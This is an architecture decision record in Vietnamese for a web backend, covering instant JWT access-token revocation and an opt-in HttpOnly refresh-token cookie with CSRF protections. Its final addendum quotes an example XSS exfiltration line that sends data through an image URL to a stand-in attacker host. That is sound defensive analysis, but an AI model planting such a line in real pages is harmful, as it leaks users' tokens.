# ADR 0017 — Thu hồi access token tức thì và refresh token qua cookie HttpOnly (opt-in)

- Trạng thái: Chấp nhận (phần A bật mặc định; phần B **tắt mặc định**, chờ domain cùng site)
- Ngày: 2026-11-22
- Liên quan: [ADR 0002](0002-xac-thuc-jwt-refresh-token.md) (JWT + refresh token), [ADR 0010](0010-luu-token-tren-web.md) (lưu token trên web), `docs/reviews/full-review.md` (Bảo mật L1, M1)

## Bối cảnh
Hai rủi ro đã chấp nhận ở ADR 0002/0010 được rà soát lại:
- **L1**: access token (15 phút) còn dùng được sau khi admin khoá tài khoản hoặc người dùng đặt lại mật khẩu — trong 15 phút đó tài khoản bị khoá vẫn chat, vẽ bảng, gọi AI.
- **M1**: web lưu refresh token 7 ngày trong `localStorage`; một lỗi XSS thành chiếm phiên bền.

## A. Thu hồi access token (L1)
1. **Claim `sst`** trong access token = `Base64Url(HMAC-SHA256(Jwt:SigningKey, SecurityStamp))` cắt 16 byte. Không đảo ngược được, không lộ stamp thật (stamp còn là khoá của token xác nhận email/đặt lại mật khẩu của Identity) và gắn với khoá ký nên không suy ra được từ nơi khác.
2. **Kiểm trong `JwtBearerEvents.OnTokenValidated`** (`AccessTokenStatusChecker`). REST và SignalR (token qua query `access_token`) dùng chung scheme nên cùng một chỗ kiểm. Token bị từ chối (401) khi: người dùng không còn, bị admin khoá (`LockoutEnd` vô thời hạn), hoặc claim `sst` khác hash của stamp hiện tại. Khoá tạm do nhập sai mật khẩu **không** cắt phiên (như `RefreshTokenCommand`: nếu không, ai đoán sai 5 lần cũng cắt được phiên chủ tài khoản).
3. **Bộ nhớ đệm `IMemoryCache` theo userId** trong `Jwt:RevocationCacheSeconds` (mặc định 30, tối đa 60, 0 = tắt đệm). Một người dùng cùng nhiều request chỉ tốn một truy vấn 2 cột mỗi chu kỳ (test đếm: 100 lần kiểm → 1 truy vấn; 20 request HTTP → ≤ 1).
4. **Thu hồi tức thì trên cùng instance**: `SetUserLock` (khoá và mở khoá) và `ResetPassword` gọi `IAccessTokenInvalidator.Invalidate(userId)` **sau khi giao dịch commit** (gọi trước commit, một request song song có thể đệm lại stamp cũ chưa commit). Hai thao tác này đã đổi security stamp (`LockUntilUnlockedAsync`, `ResetPasswordAsync`). Instance khác (nếu có) biết sau tối đa `RevocationCacheSeconds`; hiện chạy một instance (ADR 0015).
5. **Token phát hành trước khi có claim** (không có `sst`): vẫn hợp lệ tới hết hạn 15 phút, không tra cứu. Lý do: lúc triển khai không làm văng người dùng đang đăng nhập; chỉ kéo dài cửa sổ cũ thêm tối đa 15 phút một lần. Kẻ tấn công không thêm/bỏ claim được vì token có chữ ký. Sau 15 phút mọi token mới đều có claim.
6. **Lỗi tra cứu (CSDL) → coi token còn hiệu lực (fail-open có chủ đích), ghi log Warning, không đệm kết quả lỗi.** Khi CSDL hỏng thì mọi endpoint cần dữ liệu cũng hỏng; trả 401 sẽ khiến client xoá phiên và đá người dùng hợp lệ ra vì sự cố thoáng qua. Cửa sổ rủi ro vẫn bị chữ ký và hạn 15 phút chặn.
7. **Đổi vai trò**: hiện không có endpoint đổi vai trò (chỉ seed). Khi thêm, bắt buộc gọi `UserManager.UpdateSecurityStampAsync` (hoặc `AddToRole` + stamp) và `IAccessTokenInvalidator.Invalidate` trong use case đó.
8. **Giới hạn**: kết nối SignalR đã mở không bị cắt khi thu hồi (token chỉ kiểm lúc kết nối; kết nối tự đóng khi hết hạn token theo ADR realtime). Kết nối mới bị từ chối ngay. Thay đổi hành vi nhỏ: token của người dùng bị **xoá** nay nhận 401 ở tầng xác thực (ProblemDetails không có `code` nghiệp vụ `auth.unauthenticated`).

## B. Refresh token qua cookie HttpOnly (M1) — opt-in
**Mặc định tắt** (`Auth:RefreshCookie:Enabled=false`): bản demo đang chạy và mobile không đổi hành vi.

1. **Cấu hình** `Auth:RefreshCookie`: `Enabled` (false), `Name` (`tp_rt`), `SameSite` (`Lax` | `Strict` | `None`, mặc định `Lax`), `Path` (`/api/auth`), `Domain` (tuỳ chọn), `Secure` (trống = bật ở mọi môi trường trừ Development/Testing). Cấu hình sai thì API không khởi động: `SameSite=None` mà không Secure; `Cors:AllowedOrigins` trống hoặc chứa `*`; tên/đường dẫn cookie không hợp lệ.
2. **Chọn cookie theo client**: chỉ khi `Enabled` **và** request có header `X-Client: web`. Mobile/công cụ không gửi header → nhận refresh token trong body như cũ, kể cả khi bật.
3. **Phát hành**: `/api/auth/login`, `/api/auth/google`, `/api/auth/refresh` trả `Set-Cookie: tp_rt=…; HttpOnly; Secure; SameSite=…; Path=/api/auth; Expires=<hạn refresh token>`; trong body `refreshToken` là chuỗi rỗng (JavaScript không cần thấy). `register`/`confirm-email` không phát token nên không đổi.
4. **Dùng cookie**: `/api/auth/refresh` và `/logout` đọc token từ cookie khi body trống (body có token thì dùng body). Refresh xoay vòng và ghi cookie mới; refresh 401 thì xoá cookie; logout luôn xoá cookie (cùng Path/Domain/SameSite/Secure). Lưu ý: `logout` cần access token; nếu hết hạn, web phải `refresh` trước rồi `logout` (JS không xoá được cookie HttpOnly).
5. **Chống CSRF** (cookie tự gắn vào request cross-site): (a) bắt buộc header tuỳ chỉnh `X-Client: web` — không phải header an toàn của CORS nên trình duyệt buộc preflight, và chỉ origin trong danh sách được preflight chấp nhận; không có header thì cookie bị bỏ qua (body trống → 400); (b) `Origin` phải nằm trong `Cors:AllowedOrigins` (so khớp chính xác); khi dùng cookie để xác thực (refresh/logout body trống) `Origin` là **bắt buộc**, thiếu/sai → 403 `auth.cookie_request_rejected` và không đụng tới phiên; login/google từ origin lạ cũng bị từ chối; (c) cookie `Path` hẹp + SameSite. CORS `AllowCredentials` chỉ bật cùng `Enabled`, chỉ với origin liệt kê (không bao giờ `*`).
6. **Cài đặt**: `RefreshCookieFilter` (endpoint filter, chỉ xử lý HTTP: đọc/ghi cookie, kiểm Origin); use case không đổi.

### Đánh đổi (vì sao mặc định tắt)
- Web (Cloudflare Pages `*.pages.dev`) và API (`*.onrender.com`) là **cross-site**: cookie cần `SameSite=None; Secure` và là cookie bên thứ ba. Safari (ITP) và Firefox (chế độ chặn nghiêm ngặt) đã chặn/thu hẹp, Chrome dự kiến hạn chế tiếp → đăng nhập có thể **hỏng im lặng** sau khi tải lại. Với `Lax/Strict` thì trình duyệt không gửi cookie trong fetch cross-site.
- Khuyến nghị: dùng **domain tuỳ chỉnh cùng site** (vd. `app.example.com` và `api.example.com`, `Domain=.example.com`, `SameSite=Lax`) trước khi bật. Hiện chưa có domain nên không bật ở demo.
- XSS vẫn dùng được phiên đang mở (gọi API bằng cookie ngay trên trang) nhưng **không đánh cắp được refresh token** để dùng từ máy khác sau khi đóng tab — đó là phần rủi ro M1 giảm được. Access token (15 phút) vẫn nằm trong bộ nhớ trang.
- Web cần sửa để dùng: gửi `X-Client: web` và `credentials: "include"` cho `/api/auth/*`; không lưu `tp.rt` nữa; khi tải trang, gọi `refresh` (body rỗng) để lấy access token; chấp nhận `refreshToken` rỗng trong body. Việc này làm ở web (chưa làm trong thay đổi backend này).
- Phương án đã loại: bắt buộc cookie cho mọi client (làm hỏng mobile và bản demo); `SameSite=Strict` mặc định cho cross-site (không gửi cookie); token CSRF kép (header `X-Client` + Origin đã đủ cho API JSON không form).

## Hệ quả
- Không migration. Cấu hình mới: `Jwt:RevocationCacheSeconds`, `Auth:RefreshCookie:*`.
- Test: `AccessTokenStatusCheckerTests` (unit), `AccessTokenRevocationTests` và `RefreshCookieTests` (tích hợp).

## Bổ sung sau review nhánh (2026-11-23)
- **Liên kết Google xoá đệm thu hồi (R1).** `GoogleLoginCommandHandler` gọi `IAccessTokenInvalidator.Invalidate` sau khi giao dịch liên kết commit (liên kết với tài khoản chưa xác nhận xoá mật khẩu và đổi security stamp): token mới (stamp mới) được chấp nhận ngay, không bị 401 tới `RevocationCacheSeconds`; claim stamp cũ bị từ chối ngay. Lưu ý: tài khoản chưa xác nhận email không đăng nhập được nên thực tế khó có token cũ — đây là phòng thủ chiều sâu và sửa lỗi cache cũ.
- **SignalR đang mở không bị cắt khi khoá/đặt lại mật khẩu (R2) — rủi ro chấp nhận.** Access token chỉ được kiểm khi **bắt tay** (negotiate/kết nối); kết nối WebSocket đã mở (chat, notification, classroom, quiz-battle) vẫn sống sau khi admin khoá hoặc người dùng đặt lại mật khẩu, tới khi client ngắt/mạng đứt. Không sửa gọn được: `IPresenceTracker` chỉ lưu `connectionId`, không giữ `HubCallerContext`, và `IHubContext` không có API đóng kết nối theo người dùng; làm đúng cần registry `HubCallerContext` (hoặc `IHubFilter` kiểm stamp mỗi lệnh gọi hub) — hạ tầng không nhỏ. Giảm nhẹ: mọi lệnh hub vẫn đi qua handler kiểm quyền nghiệp vụ và dữ liệu; kết nối mới bị từ chối ngay; người dùng bị khoá không đăng nhập/refresh lại được. Backlog: `IHubFilter` kiểm `AccessTokenStatusChecker` mỗi lần gọi hub (dùng đệm 30 s, không thêm truy vấn đáng kể) rồi `Context.Abort()`.
- **CSP `img-src https:` làm yếu phòng thủ khi XSS (đánh đổi, chưa sửa — web).** `web/build/pagesHeaders.ts` cho ảnh từ mọi host HTTPS (ảnh đại diện/ảnh chat/Cloudinary), nên một XSS có thể rò dữ liệu qua URL ảnh (`new Image().src = "https://kẻ-xấu/?d=..."`). Ở chế độ mặc định refresh token nằm `localStorage`, nên XSS + rò ảnh lấy được token 7 ngày. Đề xuất: (1) bật chế độ cookie HttpOnly (phần B) khi có domain cùng site — XSS không đọc được refresh token; (2) giới hạn `img-src` về đúng host ảnh (`'self' data: blob:` + `res.cloudinary.com` + origin API). Chưa sửa vì ngoài phạm vi backend và cần xác định host ảnh khi triển khai.
